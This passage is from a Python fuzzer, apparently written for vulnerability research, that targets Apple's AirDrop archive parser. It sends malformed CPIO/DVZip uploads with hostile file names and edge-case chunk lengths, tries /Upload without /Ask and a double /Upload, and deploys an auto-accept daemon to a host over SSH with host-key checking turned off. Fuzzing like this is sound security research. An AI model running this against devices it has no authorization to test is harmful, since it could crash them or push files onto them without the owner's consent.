            for np_name in random.sample(name_payloads, min(5, len(name_payloads))):
                if not self.running or time.time() >= deadline:
                    break
                try:
                    now = int(time.time())
                    ar = bytearray()
                    ar += odc_entry(b".\x00", b"", mode=M_DIR, ino=1, nlink=3, mtime=now)
                    ar += odc_entry(np_name, b"name_test\n", mode=M_FILE, ino=2, mtime=now)
                    ar += odc_trailer()
                    upload = dvzip_compress(bytes(ar))
                    safe = np_name[:20].hex()
                    self._send_fuzz_case(f"name_{safe}", upload)
                except Exception:
                    pass

            # Phase 10: DVZip chunk boundary attacks
            for _ in range(5):
                if not self.running or time.time() >= deadline:
                    break
                try:
                    cpio = build_simple_cpio("test.txt", b"dvzip_edge\n")
                    # Build DVZip with edge-case chunk lengths
                    clen = random.choice([1, 2, 3, 4, 0xFFFF, 0xFFFE, 0x10000, 0x10001])
                    zdata = zlib.compress(cpio, 6)
                    out = struct.pack(">I", clen) + zdata
                    out += b"\x00" * 4  # terminator
                    self._send_fuzz_case(f"dvzip_chunklen_{clen}", out)
                except Exception:
                    pass

            # Phase 11: Race conditions — /Upload without proper /Ask
            if not self.running or time.time() >= deadline:
                pass
            else:
                try:
                    cpio = build_simple_cpio("test.txt", b"race_test\n")
                    upload_data = dvzip_compress(cpio)
                    # Try sending /Upload directly (no /Ask)
                    conn = self._connect_with_retry()
                    try:
                        tid = str(uuid.uuid4()).upper()
                        up_status, _, _ = conn.post(
                            "/Upload", upload_data,
                            content_type="application/x-dvzip",
                            extra_headers={"TransferID": tid, "TotalBytes": "0"},
                            timeout=5,
                        )
                        result = {"strategy": "race_no_ask", "tid": tid,
                                  "ask_status": None, "upload_status": up_status,
                                  "error": None, "elapsed": 0, "interesting": up_status == 200}
                        with self.lock:
                            self.stats["total"] += 1
                            if up_status == 200:
                                self.stats["success"] += 1
                        self._log_result(result, upload_data)
                    except Exception as e:
                        with self.lock:
                            self.stats["total"] += 1
                    finally:
                        conn.close()
                except Exception:
                    pass

            # Phase 12: Double /Upload on same connection
            if not self.running or time.time() >= deadline:
                pass
            else:
                try:
                    conn = self._connect_with_retry()
                    try:
                        ask_plist_r, tid_r = make_ask_plist("test.txt", 12)
                        ask_body_r = plist_encode(ask_plist_r)
                        ask_st, _, _ = conn.post("/Ask", ask_body_r,
                                                 content_type="application/octet-stream",
                                                 timeout=self.timeout)
                        if ask_st == 200:
                            cpio = build_simple_cpio("test.txt", b"double_up\n")
                            up_data = dvzip_compress(cpio)
                            # First upload
                            up1_st, _, _ = conn.post("/Upload", up_data,
                                content_type="application/x-dvzip",
                                extra_headers={"TransferID": tid_r, "TotalBytes": "0"},
                                timeout=self.timeout)
                            # Second upload on same connection (unexpected!)
                            try:
                                up2_st, _, _ = conn.post("/Upload", up_data,
                                    content_type="application/x-dvzip",
                                    extra_headers={"TransferID": tid_r, "TotalBytes": "0"},
                                    timeout=5)
                                interesting = True  # server accepted 2nd upload = bug
                            except Exception:
                                interesting = False
                            result = {"strategy": "double_upload", "tid": tid_r,
                                      "ask_status": ask_st, "upload_status": up1_st,
                                      "error": "2nd_upload_attempted",
                                      "elapsed": 0, "interesting": interesting}
                            with self.lock:
                                self.stats["total"] += 1
                                if interesting:
                                    self.stats["interesting"] += 1
                            self._log_result(result, up_data)
                    finally:
                        conn.close()
                except Exception:
                    pass

            done += 1

        self._print_summary()

    def _print_summary(self):
        elapsed = time.time() - self.start_time
        s = self.stats
        print(f"\n{'='*80}")
        print(f"  FUZZER SUMMARY")
        print(f"  Total:       {s['total']}")
        print(f"  Successful:  {s['success']}")
        print(f"  Ask Fail:    {s['ask_fail']}")
        print(f"  Upload Fail: {s['upload_fail']}")
        print(f"  Crashes:     {s['crashes']}")
        print(f"  Interesting: {s['interesting']}")
        print(f"  Errors:      {s['errors']}")
        print(f"  Duration:    {elapsed:.1f}s")
        print(f"  Rate:        {s['total']/max(elapsed,0.01):.1f}/s")
        print(f"  Output:      {self.output_dir}")
        print(f"{'='*80}\n")

    def stop(self):
        self.running = False


# ─────────────────────────────────────────────────────────────────────────────
#  Deploy Auto-Accept to Target
# ─────────────────────────────────────────────────────────────────────────────

def deploy_auto_accept(ssh_host: str, user: str = "arash"):
    """SCP the auto-accept script to target and start it."""
    script_path = os.path.join(os.path.dirname(os.path.abspath(__file__)),
                               "airdrop_auto_accept.py")
    if not os.path.exists(script_path):
        print(f"  ERROR: {script_path} not found")
        sys.exit(1)

    print(f"\n  Deploying auto-accept to {user}@{ssh_host}...")

    # Kill any existing instance
    os.system(f"ssh -o StrictHostKeyChecking=no {user}@{ssh_host} "
              f"'pkill -f airdrop_auto_accept 2>/dev/null; sleep 1'")

    # SCP the script
    scp_cmd = (f"scp -o StrictHostKeyChecking=no "
               f"'{script_path}' {user}@{ssh_host}:~/airdrop_auto_accept.py")
    r = os.system(scp_cmd)
    if r != 0:
        print("  ERROR: SCP failed")
        sys.exit(1)

    print("  Script uploaded. Starting auto-accept daemon...")

    # Start it in the background via SSH
    ssh_cmd = (
        f"ssh -o StrictHostKeyChecking=no {user}@{ssh_host} "
        f"'nohup python3 ~/airdrop_auto_accept.py > ~/airdrop_auto_accept.log 2>&1 &'"
    )
    r = os.system(ssh_cmd)
    if r != 0:
        print("  ERROR: Failed to start auto-accept daemon")
        sys.exit(1)

    print(f"  Auto-accept daemon started on {ssh_host}")
    print(f"  Log: ssh {user}@{ssh_host} 'tail -f ~/airdrop_auto_accept.log'")
    print()


# ─────────────────────────────────────────────────────────────────────────────
#  CLI
# ─────────────────────────────────────────────────────────────────────────────

def main():
    parser = argparse.ArgumentParser(
        description="AirDrop Archive Parser Fuzzer — CPIO/DVZip/ZIP/gzip",
        formatter_class=argparse.RawDescriptionHelpFormatter,
    )
    parser.add_argument("-t", "--target", default=None,
                        help="Target AWDL IPv6 address (e.g. fe80::...)")
    parser.add_argument("-p", "--port", type=int, default=DEFAULT_PORT,
                        help=f"AirDrop HTTPS port (default: {DEFAULT_PORT})")
    parser.add_argument("-i", "--interface", default=DEFAULT_INTERFACE,
                        help=f"AWDL interface (default: {DEFAULT_INTERFACE})")
    parser.add_argument("--ssh-host", default=None,
                        help="Target SSH host for crash monitoring (e.g. 192.168.0.16)")
    parser.add_argument("--duration", type=int, default=3600,
                        help="Fuzzing duration in seconds (default: 3600)")
    parser.add_argument("--rounds", type=int, default=None,
                        help="Number of strategy rounds (overrides duration)")
    parser.add_argument("--output", default=None,
                        help="Output directory for results")
    parser.add_argument("--timeout", type=float, default=15,
                        help="Per-request timeout in seconds (default: 15)")
    parser.add_argument("--list-strategies", action="store_true",
                        help="List all strategies and exit")
    parser.add_argument("--deploy-auto-accept", metavar="SSH_HOST",
                        help="Deploy and start auto-accept daemon on target (e.g. 192.168.0.16)")

    args = parser.parse_args()

    if args.list_strategies:
        print(f"\n  Archive Parser Fuzzer — {len(ARCHIVE_STRATEGIES)} strategies:\n")
        for fn in ARCHIVE_STRATEGIES:
            doc = (fn.__doc__ or "").strip().split("\n")[0]
            print(f"    {fn.__name__:<40} {doc}")
        print()
        return

    if args.deploy_auto_accept:
        deploy_auto_accept(args.deploy_auto_accept)
        return

    if not args.target:
        parser.error("-t/--target is required for fuzzing")

    fuzzer = ArchiveFuzzer(
        target=args.target,
        port=args.port,
        interface=args.interface,
        ssh_host=args.ssh_host,
        output_dir=args.output,
        timeout=args.timeout,
    )

    def signal_handler(sig, frame):
        print("\n  Caught signal, stopping...")
        fuzzer.stop()

    signal.signal(signal.SIGINT, signal_handler)
    signal.signal(signal.SIGTERM, signal_handler)

    fuzzer.run_sequential(duration=args.duration, rounds=args.rounds)


if __name__ == "__main__":
    main()
